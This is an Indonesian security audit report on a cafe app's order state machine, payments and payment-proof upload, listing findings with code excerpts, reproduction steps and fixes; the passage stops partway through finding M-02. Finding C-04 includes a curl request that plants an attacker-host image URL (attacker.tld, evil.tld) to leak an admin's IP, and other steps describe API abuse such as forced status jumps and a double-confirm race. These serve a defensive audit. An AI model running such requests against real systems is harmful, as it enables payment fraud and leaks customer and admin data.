# Laporan Audit-3 (`role-inspektur` — Audit-Only Mode): Pembayaran, Upload Bukti Bayar & State Machine Order (Pelanggan ↔ Admin ↔ Kurir)

- **Tanggal Audit:** 2026-11-24
- **Peran:** `role-inspektur` (**MODE AUDIT SAJA / READ-ONLY** — 0 baris kode aplikasi diubah)
- **Target:** Sangray App (`/home/kangjessy/Documents/projects/sangray-app`)
- **Profil Risiko Proyek:** **Ketat** (`docs/project-brief.md:37` — transaksi uang & pesanan nyata)
- **Acuan Standar (Open Attribution):**
  - OWASP API Security Top 10 (2023) — API1 (BOLA/IDOR), API4 (Unrestricted Resource Consumption), API6 (Unrestricted Access to Sensitive Business Flows)
  - OWASP File Upload Cheat Sheet & CWE-362 (Concurrent Execution / TOCTOU Race Condition)
  - Konvensi & Protokol Internal Sangray (`docs/conventions.md`, `docs/project-brief.md`)

---

## 1. Ringkasan Eksekutif & Status Kelayakan

**Status Kelayakan Produksi:** **TIDAK SIAP RILIS — PERLU PERBAIKAN KRITIS SEBELUM PRODUKSI**

Audit adversarial terhadap state machine order, alur pembayaran (Transfer Bank, QRIS, COD), mekanisme unggah bukti bayar, serta sinkronisasi lintas peran (Pelanggan ↔ Admin ↔ Kurir) menemukan **4 celah `CRITICAL`**, **6 celah `HIGH`**, **6 temuan `MEDIUM`**, dan **4 temuan `LOW`** (total **20 temuan**). Temuan paling berbahaya meliputi:

1. **Tidak ada validasi transisi state machine sama sekali di backend** (`PATCH /admin/orders/:id/status` mengizinkan loncat status bebas, menghidupkan kembali order `cancelled`/`completed`, dan menyelesaikan order non-COD yang belum lunas).
2. **`POST /admin/payments/:orderId/confirm` mengizinkan pelunasan order `cancelled` dan rentan race condition (double-confirm)** sehingga dapat menciptakan duplikasi baris di tabel `payments`.
3. **Upload bukti transfer hampir pasti gagal (HTTP `413 Payload Too Large`) di produksi** karena `src/main.ts` memakai default limit Express `100kb`, sementara frontend mengirim Base64 mentah hingga 5 MB tanpa kompresi WebP.
4. **Celah keamanan pada bukti bayar:** bypass auth token (`[Irisan Audit-1 C-01]`), penerimaan URL eksternal sembarang (`https://...` / `/...`) yang memicu browser admin menembak host pihak ketiga/internal, serta ketiadaan validasi isi/magic bytes Base64.
5. **Konflik skema `app_settings` (`key = 'payment_settings'`)** antara `PaymentsModule` (nested) dan `OperationsModule` (flat) yang merusak endpoint `GET /payments/instructions/:orderNumber` begitu admin menyimpan pengaturan operasional.

| Severity | Jumlah | Fokus Utama |
| :--- | :---: | :--- |
| **CRITICAL** | **4** | State machine tanpa validasi (free-jump & resurrection), confirm payment atas order `cancelled` & double-confirm race condition, upload bukti transfer crash 413 (100KB vs 5MB tanpa kompresi), celah keamanan bukti bayar (bypass token, arbitrary URL, tanpa magic bytes) |
| **HIGH** | **6** | Race condition TOCTOU `updateOrderStatus`, `payment_expired` palsu (hanya client-side), `actorType` kurir tercatat `'admin'` & tanpa assignment, pelunasan COD tanpa entri `payments` & desync `paymentStatus`, konflik skema `payment_settings`, re-upload tanpa batas & bug status `'placed'` dianggap `'Terverifikasi'` |
| **MEDIUM** | **6** | Timestamp `deliveries` selalu NULL & COD lompati `confirmedAt` + cancel detail tanpa `cancellationReason`, QRIS dummy dengan NMID palsu, residu `localStorage` & rute demo publik, `AdminOrderDetailV2View` rusak total (`[Irisan Audit-1 C-02]`), kebocoran `accessToken` ke `api.qrserver.com`, DTO tanpa `.strict()` & `:id` tanpa `ParseUUIDPipe` (500 error) |
| **LOW** | **4** | Tabel yatim (`payment_webhook_events`, `couriers`), nomor WA hardcode & dead demo code ratusan baris, inkonsistensi rute `/v2/...`, status `refunded`/`partially_refunded` salah dilabeli `'BELUM BAYAR'` |
| **Total** | **20** | |

---

## 2. Matriks State Machine Aktual (DB vs Backend vs Frontend)

### A. Status Pesanan (`orders.status`) & Pembayaran (`orders.payment_status`)

| Status DB (`schema.ts:133`) | Diizinkan Backend (`PATCH /status`) | Perilaku Backend Aktual (`orders.repository.ts:649-736`) | Tampilan UI Pelanggan (`v2OrderHelper.ts:210-346`) | Aksi UI Admin (`AdminOrdersV2View` / `AdminOrderDetailV2View`) | Aksi UI Kurir (`CourierV2View.vue`) | Status Audit |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| `awaiting_payment` | Dari **status apa pun** ke **status apa pun** | Status awal non-COD (`paymentStatus: 'pending'`). Bisa langsung di-PATCH ke `preparing`/`completed` tanpa lunas. | Dibagi 2 di FE: `Menunggu Pembayaran` (belum submit) vs `Menunggu Verifikasi Kasir` (sudah submit bukti). | Verifikasi Pembayaran (`POST /confirm` -> `confirmed` + `paid`) atau Tolak (`cancelled`). | Disembunyikan di FE (`:381`), tapi tidak diblokir di BE. | **KRITIS**: BE tidak memblokir transisi ilegal & tidak ada expiry server-side. |
| `placed` | Dari **status apa pun** ke **status apa pun** | Status awal COD (`paymentStatus: 'unpaid'`). | `Pesanan Masuk` (step 1). **Bug di `PaymentV2View.vue:133`**: dianggap `isPaymentConfirmed = true`! | Tombol "Terima & Siapkan" langsung loncat ke `preparing` (melompati `confirmed` -> `confirmedAt` selalu `NULL`). | Tidak ditampilkan di FE, tapi bisa di-PATCH via API. | **HIGH**: `confirmedAt` kosong & bisa disubmit bukti bayar via API. |
| `confirmed` | Dari **status apa pun** ke **status apa pun** | Hasil dari `POST /confirm`. Mengisi `confirmedAt`. | `Dikonfirmasi` (step 1). | Tombol "Mulai Siapkan" -> `preparing`. | Tidak ditampilkan di FE. | **CRITICAL**: Bisa dimundurkan kembali ke `awaiting_payment` atau diloncatkan ke `completed`. |
| `preparing` | Dari **status apa pun** ke **status apa pun** | Mengisi `prepEstimateMinutes` jika dikirim. | `Sedang Disiapkan` (step 2). | Tombol "Siap Diantar" / "Siap Diambil" -> `ready`. | Ditampilkan read-only (collapse). | **HIGH**: Tidak ada guard pembayaran lunas untuk non-COD. |
| `ready` | Dari **status apa pun** ke **status apa pun** | Tidak mengubah `deliveries.status` (tetap `pending`). | `Siap Diambil` / `Siap Diantar` (step 3). | Pickup -> `completed`; GoSend -> `delivering`; Kurir Kafe -> pasif. | Tombol "Antar Sekarang" -> `delivering`. | **MEDIUM**: `deliveries.status` tidak pernah masuk `ready_for_pickup`/`picked_up`. |
| `delivering` | Dari **status apa pun** ke **status apa pun** | Sinkron `deliveries.status = 'delivering'` (**tanpa** `pickedUpAt`/`assignedAt`). Bisa diterapkan ke order `pickup`! | `Sedang Diantar` (step 3). | GoSend -> `completed`; Kurir Kafe -> pasif. | Tombol "Selesaikan" -> `completed` (checkbox COD hanya di UI). | **CRITICAL**: Order `pickup` bisa masuk `delivering`; `actorType` tercatat `'admin'`. |
| `completed` | **Tidak dikunci (non-terminal di BE!)** | Mengisi `completedAt`. Jika `cash && unpaid` -> `paymentStatus = 'paid'` (**tanpa** insert tabel `payments`). | `Selesai` (step 4). | Read-only (tombol aksi disembunyikan). | Tab Selesai (read-only). | **CRITICAL**: Bisa diubah balik ke status lain atau `cancelled` via API. |
| `cancelled` | **Tidak dikunci (non-terminal di BE!)** | Mengisi `cancelledAt` & `cancellationReason`. Sinkron `deliveries.status = 'cancelled'`. | `Dibatalkan` (step 0). | Read-only. | Tab Riwayat (read-only). | **CRITICAL**: Bisa dibangkitkan kembali (`cancelled -> preparing/completed`) & bisa di-`confirm` payment! |

---

## 3. Daftar Temuan Audit (Berurutan `CRITICAL` → `LOW`)

### A. CRITICAL

#### [C-01] Tidak Ada Validasi Transisi State Machine di `PATCH /admin/orders/:id/status` (Free-Jump, Bypass Pembayaran, & Resurrection State Terminal)
- **Lokasi:**
  - `src/modules/orders/orders.repository.ts:649-736` (`updateOrderStatus`)
  - `src/modules/orders/orders.dto.ts:98-130` (`updateOrderStatusSchema`)
- **Deskripsi Masalah:**
  Method `updateOrderStatus` langsung menulis `status: dto.status` ke database tanpa *transition allowlist*, tanpa pengecekan state terminal (`completed`, `cancelled`), tanpa pengecekan `orderType` (`pickup` vs `delivery`), dan tanpa pengecekan `paymentStatus`.
  ```ts
  // src/modules/orders/orders.repository.ts:656-659, 681
  const updatePayload: Partial<typeof orders.$inferInsert> = {
    status: dto.status,
    updatedAt: now,
  };
  ...
  await tx.update(orders).set(updatePayload).where(eq(orders.id, id));
  ```
- **Skenario Eksploitasi / Reproduksi:**
  1. **Bypass bayar non-COD:** Buat order `bank_transfer` (`status: 'awaiting_payment'`, `paymentStatus: 'pending'`). Kirim `PATCH /api/v1/admin/orders/:id/status` dengan `{ "status": "completed" }`. Server merespons `200 OK`; order kini `status: 'completed'` padahal `paymentStatus: 'pending'` (tidak pernah dibayar).
  2. **Resurrection order batal/selesai:** Kirim `PATCH` `{ "status": "preparing" }` pada order yang sudah `cancelled` atau `completed`. Server menerima dan membangkitkannya kembali.
  3. **Pelanggaran tipe layanan:** Kirim `PATCH` `{ "status": "delivering" }` pada order `orderType: 'pickup'`. Server menerima meskipun tidak ada baris `deliveries`.
  4. **Spam riwayat status:** Kirim `PATCH` `{ "status": "preparing" }` 100 kali berturut-turut; seluruhnya sukses dan membanjiri `order_status_histories`.
- **Dampak:** Kerusakan integritas data transaksi, potensi barang keluar tanpa pelunasan, pembatalan sepihak atas pesanan yang sudah selesai, serta laporan operasional/keuangan yang tidak dapat dipercaya.
- **Rekomendasi Perbaikan:** Definisikan peta transisi eksplisit per `(currentStatus, orderType, deliveryType, paymentMethod, actorRole)` di service/repository. Blokir total mutasi dari state terminal (`completed`, `cancelled`), larang masuk `preparing`/`ready`/`delivering`/`completed` jika non-COD dan `paymentStatus !== 'paid'`, larang `delivering` untuk `pickup`, dan tolak no-op transition (`oldStatus === newStatus`).

#### [C-02] `POST /admin/payments/:orderId/confirm` Mengizinkan Konfirmasi Bayar pada Order `cancelled` & Rentan Race Condition Double-Confirm
- **Lokasi:**
  - `src/modules/payments/payments.module.ts:203-255` (`PaymentsService.confirmPayment`)
- **Deskripsi Masalah:**
  1. `confirmPayment` hanya memeriksa `if (order.paymentStatus === 'paid')` (baris `:209`) dan **tidak pernah memeriksa apakah `order.status === 'cancelled'`**.
  2. Pengecekan dilakukan di luar transaksi (`findOrderById` di baris `:204`) tanpa row-level lock (`SELECT ... FOR UPDATE`) maupun conditional update (`WHERE id = $1 AND payment_status <> 'paid'`).
  3. Referensi default memakai `MANUAL-${Date.now()}` (`:214`), sehingga dua request paralel yang terpaut >= 1 ms (atau memakai referensi berbeda) sama-sama melewati pengecekan dan keduanya melakukan `tx.insert(payments)` (`:218-229`).
- **Skenario Eksploitasi / Reproduksi:**
  1. **Order batal jadi lunas:** Admin A membatalkan order (`status: 'cancelled'`, `paymentStatus: 'pending'`). Admin B (yang membuka tab lama) klik "Ya, Dana Sudah Masuk". Request `POST /api/v1/admin/payments/:orderId/confirm` sukses `200 OK`: tabel `payments` mencatat uang masuk `status: 'paid'`, `orders.payment_status` menjadi `'paid'`, sementara `orders.status` tetap `'cancelled'` (`:232`).
  2. **Double-confirm paralel:** Kirim 2 request `POST /api/v1/admin/payments/:orderId/confirm` secara bersamaan (`Promise.all`). Kedua transaksi membaca `paymentStatus === 'pending'` sebelum commit pertama selesai, menghasilkan **2 record `payments` berstatus `paid`** untuk 1 pesanan yang sama.
- **Dampak:** Rekonsiliasi keuangan ganda (omzet di tabel `payments` tercatat 2x lipat) dan anomali pesanan berstatus `cancelled` namun `paid`.
- **Rekomendasi Perbaikan:** Jalankan pengecekan di dalam transaksi dengan `SELECT ... FOR UPDATE` pada baris `orders` (atau conditional `UPDATE orders ... WHERE id = $1 AND payment_status <> 'paid' AND status NOT IN ('cancelled', 'completed') RETURNING *`), tolak jika 0 baris ter-update (`409 Conflict` / `400 Bad Request`), dan tambahkan partial unique index di DB pada `payments(order_id) WHERE status = 'paid'`.

#### [C-03] Upload Bukti Transfer Hampir Pasti Gagal di Produksi (HTTP `413 Payload Too Large` — Limit Express 100KB vs Zod 2MB vs Frontend 5MB Tanpa Kompresi)
- **Lokasi:**
  - `src/main.ts:11` (Express body-parser default JSON limit = `100kb`)
  - `src/modules/orders/orders.dto.ts:164-173` (`max(2_000_000)`)
  - `frontend/src/components/v2/payment/PaymentBankTransferCard.vue:45-71` (`file.size > 5 * 1024 * 1024`, memakai `FileReader.readAsDataURL(file)` mentah tanpa kompresi)
  - `frontend/src/utils/imageWebp.ts:53-115` (utilitas kompresi WebP tersedia namun **tidak dipakai** oleh `PaymentBankTransferCard.vue`)
- **Deskripsi Masalah:**
  Tidak ada endpoint multipart upload (`multer`) di backend; bukti bayar dikirim sebagai string Base64 di dalam JSON body ke `POST /api/v1/orders/:orderNumber/payment-proof`. Namun:
  1. `src/main.ts` tidak menaikkan limit `express.json()`, sehingga batas aktual server adalah **100 KB**.
  2. `PaymentBankTransferCard.vue:55-70` mengizinkan file hingga **5 MB** dan langsung mengonversinya menjadi Base64 (~6.67 MB string) tanpa memanggil `compressImageToWebpDataUrl`.
  3. Di sisi lain, `GET /admin/orders` (`orders.repository.ts:560-567`) melakukan `SELECT *` tanpa pagination, sehingga bila bukti Base64 berhasil masuk ke DB, setiap polling 15 detik oleh Admin/Kurir akan mengunduh seluruh string Base64 gambar dari semua pesanan.
- **Skenario Reproduksi:**
  1. Pelanggan checkout dengan `bank_transfer`.
  2. Di halaman `/pembayaran/:id`, pelanggan memilih screenshot m-Banking ukuran normal (mis. 350 KB PNG/JPG).
  3. Base64 string menjadi ~466 KB (> 100 KB limit Express).
  4. Klik "Kirim Bukti Pembayaran" -> server langsung menolak dengan **HTTP `413 Payload Too Large`**; pelanggan gagal menyelesaikan pembayaran.
- **Dampak:** Alur utama pembayaran Transfer Bank lumpuh untuk hampir seluruh gambar asli dari smartphone, sekaligus berisiko menyebabkan *memory/bandwidth bloat* parah pada `GET /admin/orders` jika limit dinaikkan tanpa memisahkan penyimpanan file.
- **Rekomendasi Perbaikan:**
  - Ideal (standar produksi): Pindahkan unggah bukti bayar ke endpoint multipart khusus dengan penyimpanan object storage / disk terproteksi (UUID filename, autentikasi token/sesi, cleanup file lama) dan simpan hanya path/object key di DB.
  - Jangka pendek (jika masih Base64): Panggil `compressImageToWebpDataUrl(file, { maxWidth: 1000, quality: 0.78 })` di `PaymentBankTransferCard.vue`, pastikan hasil `<= 500 KB`, sesuaikan `express.json({ limit: '1mb' })` di `src/main.ts`, dan kecualikan kolom `paymentProofUrl` dari `GET /admin/orders` list (hanya muat di detail/sheet verifikasi).

#### [C-04] Celah Keamanan Bukti Bayar: Bypass Auth Token (`[Irisan Audit-1 C-01]`), Arbitrary External URL / Browser SSRF, dan Tanpa Validasi Magic Bytes
- **Lokasi:**
  - `src/modules/orders/orders.repository.ts:545-557, 738-792` (`verifyOptionalAccessToken`, `submitPaymentProof`)
  - `src/modules/orders/orders.dto.ts:161-175` (`SAFE_PROOF_URL_PREFIX`, `submitPaymentProofSchema`)
  - `frontend/src/components/v2/payment/PaymentBankTransferCard.vue:51, 169`
  - `frontend/src/views/AdminOrderDetailV2View.vue:992`, `frontend/src/components/v2/admin/orders/AdminOrderPaymentVerifySheet.vue:142`
- **Deskripsi Masalah:**
  1. **Bypass Auth Token (`[Irisan Audit-1 C-01]`):** `submitPaymentProof` memanggil `verifyOptionalAccessToken`, yang melewati validasi jika `token` tidak dikirim. Penyerang cukup menebak `orderNumber` (4 digit acak/hari) untuk menimpa bukti bayar orang lain (termasuk menghapusnya dengan `paymentProofUrl: null`) sekaligus mencuri PII dari respons `findOrderById`.
  2. **Arbitrary URL & Admin Browser SSRF/Tracking:** Regex `SAFE_PROOF_URL_PREFIX = /^(https?:\/\/|\/|data:image\/(png|jpeg|jpg|webp|gif);base64,)/i` mengizinkan URL eksternal bebas (`https://evil.tld/logger.png`) maupun relative path (`/api/v1/...`). Saat kasir/admin membuka verifikasi pembayaran, browser admin otomatis memuat `<img :src="paymentProofUrl">`, mengirimkan request ke server penyerang (membocorkan IP, UA, Referer) atau menembak endpoint internal dengan cookie sesi admin (`SameSite=Lax` mengizinkan GET top-level/same-origin).
  3. **Tanpa validasi Base64 & Magic Bytes:** Regex hanya memeriksa prefix `data:image/(png|jpeg|jpg|webp|gif);base64,`. Payload setelah koma tidak pernah di-decode maupun diperiksa *file signature* (magic bytes: `89 50 4E 47` untuk PNG, `FF D8 FF` untuk JPEG, `52 49 46 46 ... 57 45 42 50` untuk WebP). Penyerang dapat menyuntikkan teks/payload sampah 2 MB.
  4. **Mismatch validasi SVG di Frontend:** `PaymentBankTransferCard.vue:51` hanya memeriksa `file.type.startsWith('image/')`, sehingga file `.svg` lolos preview FE sebelum ditolak backend.
- **Skenario Eksploitasi:**
  ```bash
  curl -X POST http://target/api/v1/orders/SG-20261124-1234/payment-proof \
    -H "Content-Type: application/json" \
    -d '{"paymentProofUrl":"https://attacker.tld/steal-admin-ip.png"}'
  ```
  Tanpa token apa pun, server mengembalikan `200 OK` beserta seluruh data pelanggan, dan begitu admin membuka order tersebut, browser admin langsung menembak `attacker.tld`.
- **Dampak:** Pengambilalihan/pemalsuan bukti bayar, kebocoran PII pelanggan, kebocoran IP/metadata sesi admin, serta injeksi data sampah ke database.
- **Rekomendasi Perbaikan:** Wajibkan `accessToken` (`safeTimingEqual`) pada `submitPaymentProof`, tolak URL eksternal/relative path (hanya terima hasil upload terverifikasi atau `data:image/(png|jpeg|webp);base64,` yang lolos decode + validasi magic bytes), dan perketat `accept="image/png,image/jpeg,image/webp"` di `PaymentBankTransferCard.vue`.

---

### B. HIGH

#### [H-01] Race Condition (TOCTOU) pada Mutasi Status Paralel di `updateOrderStatus`
- **Lokasi:** `src/modules/orders/orders.repository.ts:649-736`
- **Deskripsi Masalah:** `findOrderById(id)` dieksekusi sebelum `this.db.transaction(...)` (`:650`), dan `tx.update(orders)` (`:681`) tidak menggunakan `FOR UPDATE` maupun `WHERE status = oldStatus`.
- **Skenario Reproduksi:** Admin A klik "Batalkan Pesanan" (`cancelled`) pada saat yang sama Kurir B klik "Konfirmasi Selesai" (`completed`) untuk order COD yang sedang `delivering`. Keduanya membaca `order.status === 'delivering'`. Transaksi kedua menimpa hasil transaksi pertama secara diam-diam (mis. order yang baru dibatalkan admin berubah menjadi `completed` + `paid`, atau order yang sudah dibayar COD berubah jadi `cancelled` dengan `completedAt` tetap terisi).
- **Dampak:** *Lost update*, konflik data antara `orders`, `deliveries`, dan `order_status_histories`, serta selisih kas COD.
- **Rekomendasi Perbaikan:** Lakukan `SELECT ... FOR UPDATE` di dalam transaksi `updateOrderStatus` (atau conditional `UPDATE ... WHERE id = $1 AND status = $expectedStatus RETURNING *`) dan lempar `409 Conflict` jika status sudah berubah oleh aktor lain.

#### [H-02] Tidak Ada Expiry Otomatis di Backend — `payment_expired` Hanya Simulasi Client-Side
- **Lokasi:**
  - `frontend/src/views/PaymentV2View.vue:163-168, 283-294, 387-403`
  - `src/modules/orders/orders.repository.ts` & `src/modules/payments/payments.module.ts`
- **Deskripsi Masalah:** Ketika timer 15 menit (QRIS) atau 30 menit (Transfer Bank) habis di `PaymentV2View.vue`, fungsi `markOrderExpiredIfNeeded()` hanya mengubah ref Vue di memori browser (`status = 'cancelled'`, `cancellationReason = 'payment_expired'`) tanpa memanggil API backend. Di backend sendiri tidak ada kolom `payment_expires_at`, tidak ada *scheduled job* pembatalan otomatis, dan `submitPaymentProof` tidak mengecek umur pesanan.
- **Skenario Reproduksi:** Pelanggan membiarkan halaman `/pembayaran/:id` melewati 15 menit -> UI menampilkan "Waktu Pembayaran Habis". Namun saat pelanggan membuka `/pesanan` atau `/tracking` (atau admin membuka dashboard), order masih berstatus `awaiting_payment` aktif. Bahkan 3 hari kemudian, `POST /orders/:orderNumber/payment-proof` masih diterima `200 OK` oleh backend!
- **Dampak:** *State desync* langsung antara layar Pembayaran vs Pelacakan vs Admin, penumpukan pesanan `awaiting_payment` yatim di antrean kasir, serta pelanggan bisa membayar pesanan yang dikiranya sudah kedaluwarsa.
- **Rekomendasi Perbaikan:** Simpan `payment_expires_at` di DB saat checkout (15 menit QRIS / 30 menit Transfer), jalankan *lazy expiration* (cek saat `trackOrder`/`submitPaymentProof`/`confirmPayment`) sekaligus *background sweeper* berkala di backend yang mengubah order kedaluwarsa menjadi `cancelled` (`cancellationReason: 'payment_expired'`, `actorType: 'system'`) secara atomik.

#### [H-03] `actorType` Selalu Tercatat `'admin'` untuk Aksi Kurir & Tidak Ada Validasi Penugasan Kurir (`[Irisan Audit-1 H-02]`)
- **Lokasi:**
  - `src/modules/orders/orders.module.ts:159-167`
  - `src/modules/orders/orders.repository.ts:683-690, 722-730`
- **Deskripsi Masalah:**
  1. Selain celah RBAC yang dicatat di Audit-1 H-02 (kurir bebas memutasi status apa pun untuk order apa pun), `orders.repository.ts:686` dan `:725` men-hardcode `actorType: 'admin'` untuk seluruh panggilan `PATCH /admin/orders/:id/status`.
  2. Kolom `deliveries.courier_id` tidak pernah diisi saat kurir mengambil pesanan (`ready -> delivering`) maupun diverifikasi saat kurir menyelesaikan pesanan (`delivering -> completed`).
- **Skenario Reproduksi:** Kurir A login, memanggil `PATCH /admin/orders/:id/status` -> `completed` untuk order COD yang diantar Kurir B. Database mencatat `actorType: 'admin'` dan `deliveries.courier_id` tetap `NULL`. Saat terjadi selisih setoran uang COD, audit log tidak dapat membuktikan siapa kurir yang mengambil dan menyelesaikan pesanan tersebut.
- **Dampak:** Audit trail keuangan dan tanggung jawab setoran COD tidak dapat dipertanggungjawabkan.
- **Rekomendasi Perbaikan:** Teruskan `req.user` (termasuk `role`) ke `updateOrderStatus`, batasi role `courier` hanya pada transisi `ready -> delivering` dan `delivering -> completed` khusus order `deliveryType === 'cafe_courier'`, catat `actorType: user.role === 'courier' ? 'courier' : 'admin'`, serta ikat identitas kurir saat status berubah ke `delivering`.

#### [H-04] Pelunasan COD Otomatis Tidak Dicatat ke Tabel `payments`, Tanpa Verifikasi Nominal Tunai, & Desync `paymentStatus` di Frontend
- **Lokasi:**
  - `src/modules/orders/orders.repository.ts:670-675`
  - `src/modules/payments/payments.module.ts:218-229`
  - `frontend/src/views/CourierV2View.vue:546, 621-632, 1429-1452`
  - `frontend/src/views/AdminOrderDetailV2View.vue:248`
- **Deskripsi Masalah:**
  1. Ketika pesanan COD (`cash`) diselesaikan lewat `PATCH /admin/orders/:id/status` (`orders.repository.ts:672-674`), backend hanya mengupdate `orders.paymentStatus = 'paid'` tetapi **tidak membuat record di tabel `payments`**. Sebaliknya, pembayaran non-COD lewat `POST /admin/payments/:orderId/confirm` membuat baris di `payments`.
  2. Checkbox "Saya sudah menerima uang tunai COD" (`CourierV2View.vue:1434`) hanya validasi UI; backend tidak mewajibkan konfirmasi eksplisit (mis. `codCashConfirmed: true` / `receivedCashAmount`) saat melunasi COD.
  3. Di `AdminOrderDetailV2View.vue:248` dan `CourierV2View.vue:546`, `syncOrderPatchToCustomerStorage` memaksa `paymentStatus: nextStatus === 'completed' ? 'paid' : order.value.paymentStatus` tanpa mengecek apakah `paymentMethodCodeSnapshot === 'cash'` atau menggunakan nilai `paymentStatus` asli dari respons server.
- **Skenario Reproduksi:** Selesaikan 10 pesanan COD melalui Mode Kurir. Query `SELECT SUM(amount) FROM payments WHERE status = 'paid'` akan menunjukkan **Rp 0** untuk seluruh transaksi COD tersebut.
- **Dampak:** Laporan keuangan berbasis tabel `payments` selalu timpang terhadap total penjualan aktual di tabel `orders`, dan data lokal pelanggan bisa menampilkan `'LUNAS'` padahal backend masih `'pending'`.
- **Rekomendasi Perbaikan:** Dalam transaksi `updateOrderStatus` saat melunasi COD (`cash`), masukkan juga 1 baris ke tabel `payments` (`status: 'paid'`, `amount: order.totalAmount`, `paidAt: now`, `transactionReference: 'COD-' + order.orderNumber`), wajibkan flag konfirmasi tunai di DTO untuk COD, dan gunakan respons `updated` dari server saat menyinkronkan cache FE.

#### [H-05] Konflik Skema `app_settings` (`key = 'payment_settings'`) Antara `PaymentsModule` vs `OperationsModule` Merusak Instruksi Pembayaran
- **Lokasi:**
  - `src/modules/payments/payments.module.ts:43-57, 84-91, 140-157, 170-191`
  - `src/modules/operations/operations.module.ts:445, 474, 497-499, 528-574`
- **Deskripsi Masalah:**
  Dua modul menggunakan key database yang **persis sama** (`app_settings.key = 'payment_settings'`) dengan dua struktur JSON yang saling bertentangan:
  - `PaymentsService` menyimpan & membaca struktur **nested**: `{ bankTransfer: { bankName, accountNumber, accountHolder, instruction }, gopayQris: { merchantName, qrisImageUrl, instruction } }`.
  - `OperationsService.updateOperationsSettings` (`PUT /admin/operations/settings`, yang dipanggil oleh halaman Akun Admin V2) menimpa key `'payment_settings'` dengan struktur **flat**: `{ qrisEnabled, qrisImageUrl, bankTransferEnabled, bankName, bankAccountNumber, bankAccountHolder, codEnabled }`.
- **Skenario Reproduksi:**
  1. Admin membuka halaman Akun Admin dan menyimpan pengaturan pembayaran (`PUT /api/v1/admin/operations/settings`).
  2. Key `'payment_settings'` di DB tertimpa menjadi format flat (properti `bankTransfer` dan `gopayQris` hilang).
  3. Pelanggan membuat order `bank_transfer` / `gopay_qris` lalu frontend memanggil `GET /api/v1/payments/instructions/:orderNumber?token=...`.
  4. `PaymentsService.getInstructions()` (`:173-182`) menyebar `...settings.bankTransfer` / `...settings.gopayQris` yang bernilai `undefined` — mengembalikan instruksi kosong tanpa nomor rekening maupun URL QRIS!
- **Dampak:** Nomor rekening tujuan dan gambar QRIS dari endpoint instruksi pembayaran resmi rusak/hilang segera setelah admin mengubah pengaturan operasional.
- **Rekomendasi Perbaikan:** Gunakan `normalizePaymentChannelSettings` di `PaymentsService.getInstructions()` dan `getSettings()`, atau konsolidasikan penyimpanan `payment_settings` ke satu skema kanonis tunggal di kedua modul.

#### [H-06] `submitPaymentProof` Diizinkan pada Order COD (`placed`) & Tanpa Batas Re-upload, serta `PaymentV2View` Salah Melabeli Order COD (`placed`) Sebagai "Terverifikasi"
- **Lokasi:**
  - `src/modules/orders/orders.repository.ts:760-764, 770-789`
  - `frontend/src/views/PaymentV2View.vue:129-137, 749-767, 804-816`
- **Deskripsi Masalah:**
  1. `orders.repository.ts:760` membolehkan `submitPaymentProof` jika `order.status === 'awaiting_payment' || order.status === 'placed'`. Karena `placed` adalah status awal order **COD (`cash`)**, endpoint menerima unggahan bukti transfer untuk order tunai.
  2. Tidak ada pembatasan jumlah re-upload maupun larangan menghapus bukti yang sudah diunggah (`paymentProofUrl: null` menimpa bukti valid sebelumnya).
  3. Di `PaymentV2View.vue:129-137`:
     ```ts
     const isPaymentConfirmed = computed(() => {
       if (!order.value) return false;
       return (
         order.value.paymentStatus === 'paid' ||
         ['placed', 'confirmed', 'preparing', 'ready', 'delivering', 'completed'].includes(
           order.value.status || '',
         )
       );
     });
     ```
     Status `'placed'` (COD `unpaid`) dianggap `isPaymentConfirmed = true`, sehingga UI menampilkan badge hijau **"Terverifikasi — Pembayaranmu sudah dikonfirmasi kasir"** padahal belum dibayar!
- **Skenario Reproduksi:** Buka `/pembayaran/<orderNumber-COD>?t=<token>`. Layar menampilkan "Pembayaran Terverifikasi" meskipun `paymentStatus === 'unpaid'`. Selain itu, panggil `POST /orders/<orderNumber-COD>/payment-proof` -> sukses `200 OK`.
- **Dampak:** Pelanggan COD bisa mengira tagihannya sudah lunas dan menolak membayar ke kurir; spam re-upload mengotori `order_status_histories`.
- **Rekomendasi Perbaikan:** Di backend, batasi `submitPaymentProof` hanya untuk `order.status === 'awaiting_payment'` dan `order.paymentMethodCodeSnapshot !== 'cash'`, tolak `paymentProofUrl: null` jika metode `bank_transfer`, serta batasi frekuensi/jumlah re-upload. Di `PaymentV2View.vue`, tentukan `isPaymentConfirmed` murni dari `order.value.paymentStatus === 'paid'`, dan arahkan order `cash` langsung ke `/tracking/:id`.

---

### C. MEDIUM

#### [M-01] Timestamp `deliveries` Tidak Pernah Diisi, Order COD Melompati `confirmedAt`, & Pembatalan dari Detail Admin Tidak Menyimpan `cancellationReason`
- **Lokasi:**
  - `src/modules/orders/orders.repository.ts:668-732`
  - `frontend/src/views/AdminOrdersV2View.vue:626-630`
  - `frontend/src/views/AdminOrderDetailV2View.vue:265-272, 297-301`
- **Deskripsi Masalah:**
  1. Saat `updateOrderStatus` menyinkronkan status ke tabel `deliveries` (`:692-732`), kolom `assignedAt`, `pickedUpAt`, dan `deliveredAt` tidak pernah diisi (selalu `NULL`).
  2. Tombol "Terima & Siapkan" di Admin (`placed -> preparing`) melompati status `confirmed`, sehingga `if (dto.status === 'confirmed' && !order.confirmedAt)` (`:668`) tidak pernah tereksekusi dan `orders.confirmed_at` selalu `NULL` untuk order COD.
  3. Di `AdminOrderDetailV2View.vue:300`, payload cancel hanya `{ status: 'cancelled', note }` tanpa `cancellationReason`, sehingga `orders.cancellation_reason` selalu jatuh ke default `'Dibatalkan oleh admin kafe'` (`:677`).
- **Dampak:** Metrik SLA dapur & kurir (durasi konfirmasi, durasi antar) tidak dapat dihitung, dan pelanggan tidak melihat alasan pembatalan spesifik saat dibatalkan dari halaman detail admin.
- **Rekomendasi Perbaikan:** Isi `pickedUpAt` saat `delivering` dan `deliveredAt` saat `delivered`; isi `confirmedAt` saat transisi pertama dari `placed`/`awaiting_payment` menuju `confirmed` atau `preparing`; kirim `cancellationReason: note` dari `AdminOrderDetailV2View.vue`.

#### [M-02] QRIS Fallback Merender Matriks QR Dummy & NMID Palsu Hardcoded (`ID1026000123456`)
- **Lokasi:**
  - `frontend/src/components/v2/payment/PaymentQrisCard.vue:20-46, 151-191`
  - `src/modules/payments/payments.module.ts:53` (`https://placehold.co/400x400/png?text=QRIS+Sangray+Cafe`)
